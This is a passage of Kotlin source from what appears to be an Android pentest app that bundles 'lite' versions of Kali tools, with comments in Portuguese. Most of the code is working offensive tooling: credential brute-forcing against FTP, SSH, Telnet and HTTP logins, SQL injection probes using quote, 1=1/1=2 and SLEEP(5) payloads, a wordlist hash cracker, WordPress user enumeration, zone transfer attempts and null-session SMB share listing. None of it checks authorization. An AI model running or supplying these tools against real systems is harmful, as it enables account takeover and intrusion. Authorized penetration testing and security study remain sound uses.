        return mac.doFinal(data)
    }

    private fun prf512(pmk: ByteArray, data: ByteArray): ByteArray {
        val label = "Pairwise key expansion".toByteArray(Charsets.US_ASCII)
        val out = ByteArray(64)
        var pos = 0; var i = 0
        while (pos < 64) {
            val h = hmac("HmacSHA1", pmk, label + byteArrayOf(0) + data + byteArrayOf(i.toByte()))
            val copy = minOf(h.size, 64 - pos)
            System.arraycopy(h, 0, out, pos, copy)
            pos += copy; i++
        }
        return out
    }

    private fun minMax(a: ByteArray, b: ByteArray): ByteArray =
        if (compareBytes(a, b) <= 0) a + b else b + a

    private fun compareBytes(a: ByteArray, b: ByteArray): Int {
        val n = minOf(a.size, b.size)
        for (i in 0 until n) {
            val x = a[i].toInt() and 0xff
            val y = b[i].toInt() and 0xff
            if (x != y) return x - y
        }
        return a.size - b.size
    }

    private fun hexToBytes(s: String): ByteArray {
        val clean = s.trim()
        val out = ByteArray(clean.length / 2)
        for (i in out.indices) out[i] = clean.substring(i * 2, i * 2 + 2).toInt(16).toByte()
        return out
    }

    // ================================================= Pacote Kali (Android)

    // ------------------------------------------------------------ whatweb
    private fun whatweb(p: JSONObject): JSONObject {
        val url = normalizeUrl(p.optString("url"))
        val (code, h, body) = httpFull(url)
        val tech = JSONArray()
        fun add(name: String, ver: String = "") =
            tech.put(JSONObject().apply { put("name", name); put("version", ver) })

        h["server"]?.let { add("Server", it) }
        h["x-powered-by"]?.let { add("X-Powered-By", it) }
        Regex("""(?i)<meta name=["']generator["'] content=["']([^"']+)""").find(body)?.let { add("Generator", it.groupValues[1]) }

        val sigs = linkedMapOf(
            "WordPress" to listOf("wp-content", "wp-includes"),
            "Joomla" to listOf("/media/jui/", "Joomla!"),
            "Drupal" to listOf("sites/default/files", "Drupal.settings"),
            "Magento" to listOf("Mage.Cookies", "/skin/frontend/"),
            "Shopify" to listOf("cdn.shopify.com"),
            "Laravel" to listOf("laravel_session"),
            "Django" to listOf("csrfmiddlewaretoken", "__admin_media_prefix__"),
            "React" to listOf("data-reactroot", "__REACT_DEVTOOLS"),
            "Vue.js" to listOf("data-v-", "__vue__"),
            "Angular" to listOf("ng-version", "ng-app"),
            "jQuery" to listOf("jquery"),
            "Bootstrap" to listOf("bootstrap.min", "class=\"container"),
            "Cloudflare" to listOf("cf-ray", "__cf_bm"),
            "Google Analytics" to listOf("google-analytics.com", "gtag(", "GoogleAnalyticsObject")
        )
        val hay = body + " " + h.values.joinToString(" ")
        for ((name, needles) in sigs) if (needles.any { hay.contains(it, true) }) add(name)

        h["set-cookie"]?.let { c ->
            if (c.contains("PHPSESSID", true)) add("PHP")
            if (c.contains("JSESSIONID", true)) add("Java/JSP")
            if (c.contains("ASP.NET", true) || c.contains("ASPSESSION", true)) add("ASP.NET")
        }
        return JSONObject().apply { put("url", url); put("status", code); put("technologies", tech) }
    }

    // ------------------------------------------------------------- wafw00f
    private fun wafDetect(p: JSONObject): JSONObject {
        val base = normalizeUrl(p.optString("url"))
        val probe = base + (if (base.contains("?")) "&" else "?") + "x=" +
            java.net.URLEncoder.encode("<script>alert(1)</script>' OR 1=1-- -", "UTF-8")
        val waf = JSONArray()
        try {
            val (_, h, body) = httpFull(probe)
            val detected = linkedSetOf<String>()
            fun chk(cond: Boolean, name: String) { if (cond) detected.add(name) }
            chk(h.containsKey("cf-ray") || h["server"]?.contains("cloudflare", true) == true, "Cloudflare")
            chk(h.values.any { it.contains("incap_ses", true) } || h.containsKey("x-iinfo"), "Imperva Incapsula")
            chk(h["server"]?.contains("akamaighost", true) == true || h.containsKey("x-akamai-transformed"), "Akamai")
            chk(h.values.any { it.contains("sucuri", true) } || h.containsKey("x-sucuri-id"), "Sucuri")
            chk(h["server"]?.contains("big-ip", true) == true || h.values.any { it.contains("BIGipServer", true) }, "F5 BIG-IP")
            chk(h.containsKey("x-amz-cf-id") || h.containsKey("x-amzn-requestid"), "AWS WAF/CloudFront")
            chk(h["server"]?.contains("mod_security", true) == true || body.contains("Mod_Security", true) || body.contains("This error was generated by Mod_Security", true), "ModSecurity")
            chk(h.values.any { it.contains("barracuda", true) }, "Barracuda")
            chk(h.containsKey("x-sucuri-cache") || h.values.any { it.contains("fortiweb", true) }, "FortiWeb")
            detected.forEach { waf.put(it) }
        } catch (_: Exception) {
        }
        return JSONObject().apply { put("url", base); put("waf", waf) }
    }

    // -------------------------------------------------------------- nikto-lite
    private val niktoPaths = listOf(
        "/.git/HEAD", "/.env", "/.svn/entries", "/server-status", "/server-info",
        "/phpinfo.php", "/info.php", "/test.php", "/.htaccess", "/web.config",
        "/wp-config.php.bak", "/config.php.bak", "/backup.zip", "/backup.tar.gz",
        "/admin/", "/manager/html", "/console", "/actuator", "/actuator/env",
        "/actuator/health", "/swagger-ui.html", "/api-docs", "/.DS_Store",
        "/crossdomain.xml", "/cgi-bin/", "/adminer.php", "/phpmyadmin/",
        "/.well-known/security.txt", "/xmlrpc.php", "/wp-json/wp/v2/users"
    )
    private fun nikto(p: JSONObject): JSONObject {
        val base = normalizeUrl(p.optString("url")).trimEnd('/')
        val findings = JSONArray()
        try {
            val (_, h, _) = httpFull(base)
            h["server"]?.let { findings.put(JSONObject().apply { put("path", "(header)"); put("status", 200); put("note", "Server: $it") }) }
        } catch (_: Exception) {
        }
        val results = niktoPaths.map { path ->
            pool.submit<JSONObject?> {
                try {
                    val (code, _, _) = httpFull(base + path, "GET", 6000)
                    if (code in setOf(200, 301, 401, 403, 500))
                        JSONObject().apply { put("path", path); put("status", code); put("note", niktoNote(path, code)) }
                    else null
                } catch (_: Exception) {
                    null
                }
            }
        }.mapNotNull { it.get() }.sortedBy { it.getString("path") }
        results.forEach { findings.put(it) }
        return JSONObject().apply { put("base", base); put("findings", findings); put("tested", niktoPaths.size) }
    }

    private fun niktoNote(path: String, code: Int): String = when {
        path.contains(".git") -> "Repositório Git exposto — dump com git-dumper"
        path.contains(".env") -> "Arquivo .env — pode conter credenciais/DB"
        path.contains("actuator") -> "Spring Actuator — pode vazar env/heapdump"
        path.contains("phpinfo") || path.contains("info.php") -> "phpinfo() — info sensível do servidor"
        path.contains("server-status") -> "Apache server-status exposto"
        path.contains("swagger") || path.contains("api-docs") -> "Documentação de API exposta"
        path.contains("phpmyadmin") || path.contains("adminer") -> "Painel de banco de dados"
        path.contains("manager/html") -> "Tomcat Manager — deploy WAR se creds"
        path.contains("xmlrpc") -> "WordPress xmlrpc — brute/pingback"
        code == 403 -> "Existe mas bloqueado (403)"
        else -> "Encontrado (HTTP $code)"
    }

    // ---------------------------------------------------------- wpscan completo
    private val wpPlugins = listOf(
        "contact-form-7", "woocommerce", "elementor", "wordpress-seo", "akismet",
        "jetpack", "wordfence", "wpforms-lite", "all-in-one-seo-pack", "classic-editor",
        "really-simple-ssl", "wp-super-cache", "updraftplus", "duplicate-post",
        "mailchimp-for-wp", "google-site-kit", "litespeed-cache", "redirection"
    )
    private fun wpScan(p: JSONObject): JSONObject {
        val root = normalizeUrl(p.optString("url")).trimEnd('/')
        val (_, _, home) = httpFull(root)
        var version = ""
        Regex("""(?i)<meta name=["']generator["'] content=["']WordPress ([0-9.]+)""").find(home)?.let { version = it.groupValues[1] }
        if (version.isEmpty()) Regex("""(?i)\?ver=([0-9.]+)['"]""").find(home)?.let { version = it.groupValues[1] }

        val users = JSONArray()
        try {
            val (c, _, b) = httpFull("$root/wp-json/wp/v2/users", "GET", 8000)
            if (c == 200 && b.trim().startsWith("[")) {
                val arr = JSONArray(b)
                for (i in 0 until arr.length()) {
                    val u = arr.getJSONObject(i)
                    users.put(JSONObject().apply { put("id", u.optInt("id")); put("name", u.optString("name")); put("slug", u.optString("slug")) })
                }
            }
        } catch (_: Exception) {
        }

        val plugins = JSONArray()
        val res = wpPlugins.map { pl ->
            pool.submit<JSONObject?> {
                try {
                    val (c, _, b) = httpFull("$root/wp-content/plugins/$pl/readme.txt", "GET", 6000)
                    if (c == 200 && b.contains("Stable tag", true)) {
                        val ver = Regex("""(?i)Stable tag:\s*([0-9.]+)""").find(b)?.groupValues?.get(1) ?: "?"
                        JSONObject().apply { put("plugin", pl); put("version", ver) }
                    } else null
                } catch (_: Exception) {
                    null
                }
            }
        }.mapNotNull { it.get() }.sortedBy { it.getString("plugin") }
        res.forEach { plugins.put(it) }

        return JSONObject().apply {
            put("url", root); put("version", version); put("users", users); put("plugins", plugins)
        }
    }

    // ------------------------------------------------------------------- AXFR
    private fun axfr(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("domain"))
        val servers = JSONArray()
        val records = JSONArray()
        var vulnerable = false
        val nsList = try {
            Lookup(domain, Type.NS).run()?.mapNotNull { (it as? org.xbill.DNS.NSRecord)?.target?.toString()?.trimEnd('.') } ?: emptyList()
        } catch (_: Exception) {
            emptyList()
        }
        if (nsList.isEmpty()) throw IllegalStateException("Nenhum servidor NS encontrado para $domain.")
        for (server in nsList) {
            val srv = JSONObject().apply { put("ns", server) }
            try {
                val xfr = org.xbill.DNS.ZoneTransferIn.newAXFR(org.xbill.DNS.Name.fromString("$domain."), server, null)
                @Suppress("DEPRECATION")
                val recs = (xfr.run() as? List<*>) ?: emptyList<Any?>()
                srv.put("status", "PERMITIDO — transferência de zona funcionou!")
                srv.put("count", recs.size)
                vulnerable = true
                for (r in recs) records.put(r.toString())
            } catch (e: Exception) {
                srv.put("status", "recusado (${e.message?.take(50) ?: "erro"})")
            }
            servers.put(srv)
        }
        return JSONObject().apply {
            put("domain", domain); put("servers", servers); put("vulnerable", vulnerable); put("records", records)
        }
    }

    // -------------------------------------------------------- hydra-lite (brute)
    private fun bruteforce(p: JSONObject): JSONObject {
        val type = p.optString("type", "http-basic")
        val users = jsonArrToList(p.optJSONArray("users"))
        val passes = jsonArrToList(p.optJSONArray("passes"))
        if (users.isEmpty() || passes.isEmpty()) throw IllegalArgumentException("Informe usuários e senhas.")
        if (users.size * passes.size > 2000) throw IllegalArgumentException("Muitas combinações (máx 2000). Reduza as listas.")

        val found = JSONArray()
        var tested = 0
        val failStr = p.optString("fail")
        outer@ for (u in users) for (pw in passes) {
            tested++
            val ok = try {
                when (type) {
                    "ftp" -> ftpTry(cleanHost(p.optString("target")), p.optInt("port", 21), u, pw)
                    "ssh" -> sshTry(cleanHost(p.optString("target")), p.optInt("port", 22), u, pw)
                    "telnet" -> telnetTry(cleanHost(p.optString("target")), p.optInt("port", 23), u, pw)
                    "http-basic" -> {
                        val auth = "Basic " + java.util.Base64.getEncoder().encodeToString("$u:$pw".toByteArray())
                        val (code, _, _) = httpFull(normalizeUrl(p.optString("target")), "GET", 8000, auth)
                        code != 401 && code != 403
                    }
                    "http-form" -> {
                        val tmpl = p.optString("body")
                        val body = tmpl.replace("^USER^", java.net.URLEncoder.encode(u, "UTF-8"))
                            .replace("^PASS^", java.net.URLEncoder.encode(pw, "UTF-8"))
                        val (_, _, resp) = httpFull(normalizeUrl(p.optString("target")), "POST", 8000, null, body)
                        failStr.isNotEmpty() && !resp.contains(failStr, true)
                    }
                    else -> false
                }
            } catch (_: Exception) {
                false
            }
            if (ok) {
                found.put(JSONObject().apply { put("user", u); put("pass", pw) })
                if (p.optBoolean("stopfirst", true)) break@outer
            }
        }
        return JSONObject().apply { put("type", type); put("found", found); put("tested", tested) }
    }

    private fun ftpTry(host: String, port: Int, user: String, pass: String): Boolean {
        Socket().use { s ->
            s.connect(InetSocketAddress(host, port), 6000)
            s.soTimeout = 6000
            val out = s.getOutputStream()
            val inp = s.getInputStream()
            fun read(): String {
                val b = ByteArray(512); val n = try { inp.read(b) } catch (e: Exception) { -1 }
                return if (n > 0) String(b, 0, n) else ""
            }
            read()
            out.write("USER $user\r\n".toByteArray()); out.flush(); read()
            out.write("PASS $pass\r\n".toByteArray()); out.flush()
            val resp = read()
            return resp.startsWith("230")
        }
    }

    // Autenticacao por senha via SSH2 (Ncrack-lite). Usa o fork mwiede/jsch
    // (puro Java, sem dependencia nativa) so para o handshake + auth; nao abre shell.
    private fun sshTry(host: String, port: Int, user: String, pass: String): Boolean {
        val jsch = com.jcraft.jsch.JSch()
        val session = jsch.getSession(user, host, port)
        session.setPassword(pass)
        session.setConfig("StrictHostKeyChecking", "no")
        session.setConfig("PreferredAuthentications", "password,keyboard-interactive")
        return try {
            session.connect(6000)
            session.isConnected
        } catch (_: Exception) {
            false
        } finally {
            if (session.isConnected) session.disconnect()
        }
    }

    // Forca bruta Telnet (Crowbar-lite), via socket cru: Telnet nao tem codigo de
    // retorno como o FTP, entao o sucesso e inferido heuristicamente - ausencia de
    // mensagens de erro/novo prompt de login, mais presenca de um prompt de shell
    // comum ($, #, %, >). Pode gerar falsos negativos em sistemas com prompts incomuns.
    private fun telnetTry(host: String, port: Int, user: String, pass: String): Boolean {
        Socket().use { s ->
            s.connect(InetSocketAddress(host, port), 6000)
            s.soTimeout = 4000

            // Remove sequencias de negociacao Telnet (IAC cmd opcao) do fluxo bruto.
            fun stripIac(buf: ByteArray, n: Int): String {
                val sb = StringBuilder()
                var i = 0
                while (i < n) {
                    val b = buf[i].toInt() and 0xFF
                    if (b == 0xFF && i + 2 < n) { i += 3; continue }
                    if (b in 0x20..0x7E || b == 10 || b == 13) sb.append(b.toChar())
                    i++
                }
                return sb.toString()
            }

            val inp = s.getInputStream()
            val out = s.getOutputStream()
            fun readFor(ms: Long): String {
                val sb = StringBuilder()
                val end = System.currentTimeMillis() + ms
                val buf = ByteArray(2048)
                while (System.currentTimeMillis() < end) {
                    try {
                        if (inp.available() > 0) {
                            val n = inp.read(buf)
                            if (n > 0) sb.append(stripIac(buf, n)) else break
                        } else {
                            Thread.sleep(100)
                        }
                    } catch (_: Exception) {
                        break
                    }
                }
                return sb.toString()
            }

            readFor(1500)
            out.write("$user\r\n".toByteArray()); out.flush()
            readFor(800)
            out.write("$pass\r\n".toByteArray()); out.flush()
            val after = readFor(2000).lowercase()
            if (after.contains("incorrect") || after.contains("failed") ||
                after.contains("denied") || after.contains("invalid") ||
                after.contains("login:") || after.contains("username:")
            ) return false
            return after.contains("$") || after.contains("#") || after.contains("%") || after.contains(">")
        }
    }

    // ------------------------------------------------------------ sqlmap-lite
    private val sqlErrors = listOf(
        "sql syntax", "mysql_fetch", "ORA-0", "SQLServer", "Microsoft OLE DB",
        "PostgreSQL", "syntax error at or near", "Unclosed quotation",
        "quoted string not properly terminated", "Warning: mysql", "SQLite3::",
        "You have an error in your SQL"
    )
    private fun sqli(p: JSONObject): JSONObject {
        val url = normalizeUrl(p.optString("url"))
        if (!url.contains("=")) throw IllegalArgumentException("A URL precisa ter um parâmetro (ex.: ...?id=1).")
        val findings = JSONArray()
        fun add(kind: String, sev: String, detail: String) =
            findings.put(JSONObject().apply { put("kind", kind); put("severity", sev); put("detail", detail) })

        val (_, _, baseBody) = httpFull(url)
        val baseLen = baseBody.length

        // Error-based
        try {
            val (_, _, eBody) = httpFull("$url'")
            sqlErrors.firstOrNull { eBody.contains(it, true) }?.let {
                add("Error-based", "alto", "Erro SQL exposto ao injetar aspa: \"$it\"")
            }
        } catch (_: Exception) {
        }
        // Boolean-based
        try {
            val (_, _, tBody) = httpFull("$url%20AND%201=1")
            val (_, _, fBody) = httpFull("$url%20AND%201=2")
            if (Math.abs(tBody.length - baseLen) < 40 && Math.abs(fBody.length - baseLen) > 120)
                add("Boolean-based", "alto", "Resposta muda entre 1=1 e 1=2 (base=$baseLen, true=${tBody.length}, false=${fBody.length})")
        } catch (_: Exception) {
        }
        // Time-based
        try {
            val t0 = System.currentTimeMillis()
            httpFull("$url%20AND%20SLEEP(5)", "GET", 15000)
            val dt = System.currentTimeMillis() - t0
            if (dt in 4500..12000) add("Time-based", "alto", "Atraso de ${dt}ms ao injetar SLEEP(5) — provável blind SQLi")
        } catch (_: Exception) {
        }
        return JSONObject().apply { put("url", url); put("findings", findings) }
    }

    // ----------------------------------------------------------- cracker de hash
    private fun hashCrack(p: JSONObject): JSONObject {
        val hash = p.optString("hash").trim().lowercase()
        var type = p.optString("type", "auto").lowercase()
        val words = jsonArrToList(p.optJSONArray("words"))
        if (hash.isEmpty() || words.isEmpty()) throw IllegalArgumentException("Informe o hash e a wordlist.")
        if (type == "auto") type = when (hash.length) {
            32 -> "md5"; 40 -> "sha1"; 64 -> "sha256"; 128 -> "sha512"; else -> "md5"
        }
        val algo = when (type) {
            "md5" -> "MD5"; "sha1" -> "SHA-1"; "sha256" -> "SHA-256"; "sha512" -> "SHA-512"
            else -> throw IllegalArgumentException("Tipo não suportado: $type (use md5/sha1/sha256/sha512).")
        }
        val found = AtomicReference<String?>(null)
        val counter = AtomicInteger(0)
        val chunkSize = (words.size + 7) / 8
        words.chunked(if (chunkSize < 1) 1 else chunkSize).map { chunk ->
            pool.submit {
                val md = MessageDigest.getInstance(algo)
                for (w in chunk) {
                    if (found.get() != null) break
                    val h = md.digest(w.toByteArray(Charsets.UTF_8)).joinToString("") { "%02x".format(it) }
                    md.reset()
                    counter.incrementAndGet()
                    if (h == hash) { found.set(w); break }
                }
            }
        }.forEach { it.get() }
        val pw = found.get()
        return JSONObject().apply {
            put("type", type); put("tested", counter.get()); put("found", pw != null)
            if (pw != null) put("password", pw)
        }
    }

    // ------------------------------------------------------------------- cewl
    private fun cewl(p: JSONObject): JSONObject {
        val url = normalizeUrl(p.optString("url"))
        val minLen = p.optInt("min", 5).coerceIn(3, 20)
        val (_, _, raw) = httpFull(url)
        val text = raw.replace(Regex("(?is)<script.*?</script>"), " ")
            .replace(Regex("(?is)<style.*?</style>"), " ")
            .replace(Regex("<[^>]+>"), " ")
        val freq = HashMap<String, Int>()
        Regex("[A-Za-zÀ-ÿ]{$minLen,20}").findAll(text).forEach {
            val w = it.value.lowercase(); freq[w] = (freq[w] ?: 0) + 1
        }
        val arr = JSONArray()
        freq.entries.sortedByDescending { it.value }.take(300).forEach {
            arr.put(JSONObject().apply { put("word", it.key); put("count", it.value) })
        }
        return JSONObject().apply { put("url", url); put("unique", freq.size); put("words", arr) }
    }

    // ------------------------------------------------------- sslscan (ciphers)
    private fun sslScan(p: JSONObject): JSONObject {
        var host = p.optString("url").trim().removePrefix("https://").removePrefix("http://").trimEnd('/')
        host = host.substringBefore('/').substringBefore(':')
        if (host.isEmpty()) throw IllegalArgumentException("Informe um host.")
        val ctx = SSLContext.getInstance("TLS")
        ctx.init(null, arrayOf(TrustAllManager()), java.security.SecureRandom())
        val sf = ctx.socketFactory
        val accepted = JSONArray()
        val weak = JSONArray()
        for (c in sf.supportedCipherSuites) {
            try {
                val s = sf.createSocket() as javax.net.ssl.SSLSocket
                s.enabledCipherSuites = arrayOf(c)
                s.connect(InetSocketAddress(host, 443), 3500)
                s.soTimeout = 3500
                s.startHandshake()
                s.close()
                accepted.put(c)
                if (c.contains("RC4") || c.contains("_DES_") || c.contains("3DES") ||
                    c.contains("NULL") || c.contains("EXPORT") || c.contains("_MD5") || c.contains("anon")
                ) weak.put(c)
            } catch (_: Exception) {
            }
        }
        return JSONObject().apply {
            put("host", host); put("accepted", accepted); put("weak", weak)
        }
    }

    // -------------------------------------------------------- Analisador de APK
    private fun apkList(p: JSONObject): JSONObject {
        val pm = webView.context.applicationContext.packageManager
        val pkg = p.optString("package").trim()
        if (pkg.isNotEmpty()) {
            val flags = PackageManager.GET_PERMISSIONS or PackageManager.GET_ACTIVITIES or
                PackageManager.GET_SERVICES or PackageManager.GET_RECEIVERS or PackageManager.GET_PROVIDERS
            val pi: PackageInfo = pm.getPackageInfo(pkg, flags)
            val ai = pi.applicationInfo
            val perms = JSONArray()
            pi.requestedPermissions?.forEach { perms.put(it) }
            val exported = JSONArray()
            pi.activities?.filter { it.exported }?.forEach { exported.put(JSONObject().apply { put("type", "activity"); put("name", it.name) }) }
            pi.services?.filter { it.exported }?.forEach { exported.put(JSONObject().apply { put("type", "service"); put("name", it.name) }) }
            pi.receivers?.filter { it.exported }?.forEach { exported.put(JSONObject().apply { put("type", "receiver"); put("name", it.name) }) }
            pi.providers?.filter { it.exported }?.forEach { exported.put(JSONObject().apply { put("type", "provider"); put("name", it.name) }) }
            return JSONObject().apply {
                put("package", pkg)
                put("label", pm.getApplicationLabel(ai).toString())
                put("version", pi.versionName ?: "")
                put("min_sdk", ai.minSdkVersion)
                put("target_sdk", ai.targetSdkVersion)
                put("debuggable", (ai.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0)
                put("allow_backup", (ai.flags and ApplicationInfo.FLAG_ALLOW_BACKUP) != 0)
                put("system", (ai.flags and ApplicationInfo.FLAG_SYSTEM) != 0)
                put("permissions", perms)
                put("exported", exported)
            }
        } else {
            val q = p.optString("query").trim().lowercase()
            val apps = pm.getInstalledPackages(0)
            val list = JSONArray()
            apps.mapNotNull { it.applicationInfo?.let { ai -> Pair(it.packageName, pm.getApplicationLabel(ai).toString()) } }
                .filter { q.isEmpty() || it.first.lowercase().contains(q) || it.second.lowercase().contains(q) }
                .sortedBy { it.second.lowercase() }
                .take(400)
                .forEach { list.put(JSONObject().apply { put("package", it.first); put("label", it.second) }) }
            return JSONObject().apply { put("count", list.length()); put("apps", list) }
        }
    }

    // ------------------------------------------------- Auditoria do Aparelho
    // "Lynis-lite": nao audita um servidor Linux (o Android nao da acesso a isso
    // sem root); audita o PROPRIO aparelho - versao/patch de seguranca, opcoes de
    // desenvolvedor, ADB, bloqueio de tela, criptografia e indicios de root.
    // Nota 0-100 (mesma escala A-F de headers()), sem precisar de permissao nova.
    private fun deviceAudit(): JSONObject {
        val ctx = webView.context.applicationContext
        var score = 0
        val checks = JSONArray()

        fun addCheck(name: String, points: Int, maxPoints: Int, detail: String, advice: String = "") {
            score += points
            checks.put(JSONObject().apply {
                put("name", name); put("points", points); put("max_points", maxPoints)
                put("ok", points >= maxPoints); put("detail", detail)
                if (advice.isNotEmpty()) put("advice", advice)
            })
        }

        val sdk = Build.VERSION.SDK_INT
        addCheck(
            "Versão do Android", if (sdk >= 29) 15 else 0, 15,
            "API $sdk (Android ${Build.VERSION.RELEASE})",
            if (sdk >= 29) "" else "Versão antiga do Android - pode não receber mais atualizações de segurança."
        )

        var patchDays = -1
        try {
            val fmt = java.text.SimpleDateFormat("yyyy-MM-dd", java.util.Locale.US)
            fmt.parse(Build.VERSION.SECURITY_PATCH)?.let {
                patchDays = ((System.currentTimeMillis() - it.time) / 86_400_000L).toInt()
            }
        } catch (_: Exception) {
        }
        val patchPoints = when {
            patchDays in 0..180 -> 15
            patchDays in 181..365 -> 8
            else -> 0
        }
        addCheck(
            "Patch de segurança", patchPoints, 15,
            if (patchDays >= 0) "Último patch: ${Build.VERSION.SECURITY_PATCH} ($patchDays dias atrás)"
            else "Não foi possível ler a data do patch.",
            if (patchPoints < 15) "Patch de segurança desatualizado - procure por atualização do sistema." else ""
        )

        val devOptionsOn = try {
            android.provider.Settings.Global.getInt(
                ctx.contentResolver, android.provider.Settings.Global.DEVELOPMENT_SETTINGS_ENABLED, 0
            ) == 1
        } catch (_: Exception) { false }
        addCheck(
            "Opções de desenvolvedor", if (!devOptionsOn) 10 else 0, 10,
            if (devOptionsOn) "Ativadas" else "Desativadas",
            if (devOptionsOn) "Desative as Opções de Desenvolvedor fora de sessões de teste." else ""
        )

        val adbOn = try {
            android.provider.Settings.Global.getInt(
                ctx.contentResolver, android.provider.Settings.Global.ADB_ENABLED, 0
            ) == 1
        } catch (_: Exception) { false }
        addCheck(
            "Depuração USB (ADB)", if (!adbOn) 15 else 0, 15,
            if (adbOn) "Ativada" else "Desativada",
            if (adbOn) "Desligue a depuração USB fora de sessões de desenvolvimento/teste." else ""
        )

        val locked = try {
            (ctx.getSystemService(Context.KEYGUARD_SERVICE) as? android.app.KeyguardManager)?.isDeviceSecure == true
        } catch (_: Exception) { false }
        addCheck(
            "Bloqueio de tela", if (locked) 20 else 0, 20,
            if (locked) "PIN/padrão/senha/biometria configurado" else "Nenhum bloqueio de tela configurado",
            if (!locked) "Configure PIN, padrão, senha ou biometria." else ""
        )

        val encStatus = try {
            (ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as? android.app.admin.DevicePolicyManager)
                ?.storageEncryptionStatus
        } catch (_: Exception) { null }
        val encrypted = encStatus == android.app.admin.DevicePolicyManager.ENCRYPTION_STATUS_ACTIVE ||
            encStatus == android.app.admin.DevicePolicyManager.ENCRYPTION_STATUS_ACTIVE_PER_USER ||
            encStatus == android.app.admin.DevicePolicyManager.ENCRYPTION_STATUS_ACTIVE_DEFAULT_KEY
        addCheck(
            "Criptografia de armazenamento", if (encrypted) 15 else 0, 15,
            if (encrypted) "Ativa" else "Não detectada como ativa",
            if (!encrypted) "A maioria dos Androids modernos criptografa por padrão; verifique nas configurações se isto aparecer." else ""
        )

        val rootPaths = listOf(
            "/system/bin/su", "/system/xbin/su", "/sbin/su", "/system/sd/xbin/su",
            "/data/local/xbin/su", "/data/local/bin/su", "/data/local/su",
            "/system/bin/failsafe/su", "/su/bin/su", "/data/adb/magisk", "/sbin/.magisk"
        )
        val rootHit = try { rootPaths.firstOrNull { java.io.File(it).exists() } } catch (_: Exception) { null }
        val testKeys = Build.TAGS?.contains("test-keys") == true
        val rootSignal = rootHit != null || testKeys
        addCheck(
            "Indícios de root", if (!rootSignal) 10 else 0, 10,
            when {
                rootHit != null -> "Encontrado: $rootHit"
                testKeys -> "Build do sistema assinada com test-keys"
                else -> "Nenhum indício encontrado"
            },
            if (rootSignal) "Um aparelho com root (ou indícios dele) muda o modelo de ameaça - evite usá-lo com dados sensíveis." else ""
        )

        val grade = when {
            score >= 90 -> "A"; score >= 75 -> "B"; score >= 50 -> "C"; score >= 25 -> "D"; else -> "F"
        }
        val selfDebuggable = (ctx.applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0

        return JSONObject().apply {
            put("model", "${Build.MANUFACTURER} ${Build.MODEL}")
            put("score", score); put("grade", grade)
            put("checks", checks)
            put("self_debuggable", selfDebuggable)
        }
    }

    // --------------------------------------------------------- SMB (SMBmap-lite)
    // jcifs-ng so fala o protocolo de arquivos (SMB1/2/3) - NAO implementa DCE/RPC
    // (SAMR/LSA), entao nao da pra fazer enumeracao de usuarios/SIDs tipo
    // Enum4linux/RPCClient/LookupSID de verdade com ela. O que da pra fazer bem
    // e o que o SMBmap faz: listar shares do host e testar se cada um é acessível
    // (anonimo ou com credenciais), listando os arquivos do topo de cada um.
    private fun smbShares(p: JSONObject): JSONObject {
        val host = cleanHost(p.optString("host"))
        if (host.isEmpty()) throw IllegalArgumentException("Host nao informado.")
        val user = p.optString("user").trim()
        val pass = p.optString("pass")
        val domain = p.optString("domain").trim()

        val base: jcifs.CIFSContext = jcifs.context.SingletonContext.getInstance()
        val auth = if (user.isNotEmpty())
            jcifs.smb.NtlmPasswordAuthenticator(domain.ifEmpty { null }, user, pass)
        else
            jcifs.smb.NtlmPasswordAuthenticator("", "", "") // tenta sessao nula/anonima
        val ctx = base.withCredentials(auth)

        val shareNames: Array<String> = try {
            jcifs.smb.SmbFile("smb://$host/", ctx).list()
        } catch (e: Exception) {
            throw IllegalArgumentException("Falha ao listar shares de '$host': ${e.message}")
        }

        val shares = JSONArray()
        for (raw in shareNames) {
            val shareName = raw.trimEnd('/')
            if (shareName.isEmpty() || shareName.endsWith("$")) continue // pula shares admin (C$, IPC$...)
            val entry = JSONObject().apply { put("name", shareName) }
            try {
                val shareFile = jcifs.smb.SmbFile("smb://$host/$shareName/", ctx)
                val files = shareFile.list()
                entry.put("accessible", true)
                entry.put("entry_count", files.size)
                val arr = JSONArray()
                files.take(50).forEach { arr.put(it) }
                entry.put("entries", arr)
            } catch (e: Exception) {
                entry.put("accessible", false)
                entry.put("error", e.message ?: "sem acesso")
            }
            shares.put(entry)
        }
        return JSONObject().apply {
            put("host", host); put("anonymous", user.isEmpty()); put("shares", shares)
        }
    }

    // --------------------------------------------------------------- snmpwalk
    private fun snmpWalk(p: JSONObject): JSONObject {
        val host = cleanHost(p.optString("host"))
        if (host.isEmpty()) throw IllegalArgumentException("Host nao informado.")
        val community = p.optString("community").ifBlank { "public" }
        val baseOidStr = p.optString("oid").ifBlank { "1.3.6.1.2.1.1" } // system (sysDescr etc.)
        val port = p.optInt("port", 161)
        val useV1 = p.optString("version") == "1"

        val transport = org.snmp4j.transport.DefaultUdpTransportMapping()
        val snmp = org.snmp4j.Snmp(transport)
        val results = JSONArray()
        try {
            snmp.listen()
            // CommunityTarget<A> eh generico (snmp4j 3.x) - precisa do witness
            // explicito, senao o Kotlin nao infere o tipo e o send() abaixo quebra.
            val target = org.snmp4j.CommunityTarget<org.snmp4j.smi.UdpAddress>()
            target.community = org.snmp4j.smi.OctetString(community)
            target.address = org.snmp4j.smi.UdpAddress("$host/$port")
            target.retries = 1
            target.timeout = 2500
            target.version = if (useV1) org.snmp4j.mp.SnmpConstants.version1 else org.snmp4j.mp.SnmpConstants.version2c

            val baseOid = org.snmp4j.smi.OID(baseOidStr)
            var currentOid = baseOid
            var iterations = 0
            while (iterations < 300 && results.length() < 500) {
                iterations++
                val pdu = org.snmp4j.PDU()
                pdu.add(org.snmp4j.smi.VariableBinding(currentOid))
                pdu.type = org.snmp4j.PDU.GETNEXT
                val event = snmp.send(pdu, target) ?: break
                val response = event.response
                    ?: throw IllegalArgumentException("Sem resposta do agente SNMP em '$host:$port' (timeout/community incorreta).")
                if (response.errorStatus != 0 || response.size() == 0) break
                val vb = response.get(0)
                val oid = vb.oid ?: break
                if (!oid.startsWith(baseOid) || oid == currentOid) break
                results.put(JSONObject().apply {
                    put("oid", oid.toString()); put("value", vb.variable.toString())
                })
                currentOid = oid
            }
        } finally {
            try { snmp.close() } catch (_: Exception) {
            }
        }
        return JSONObject().apply {
            put("host", host); put("base_oid", baseOidStr); put("count", results.length()); put("results", results)
        }
    }

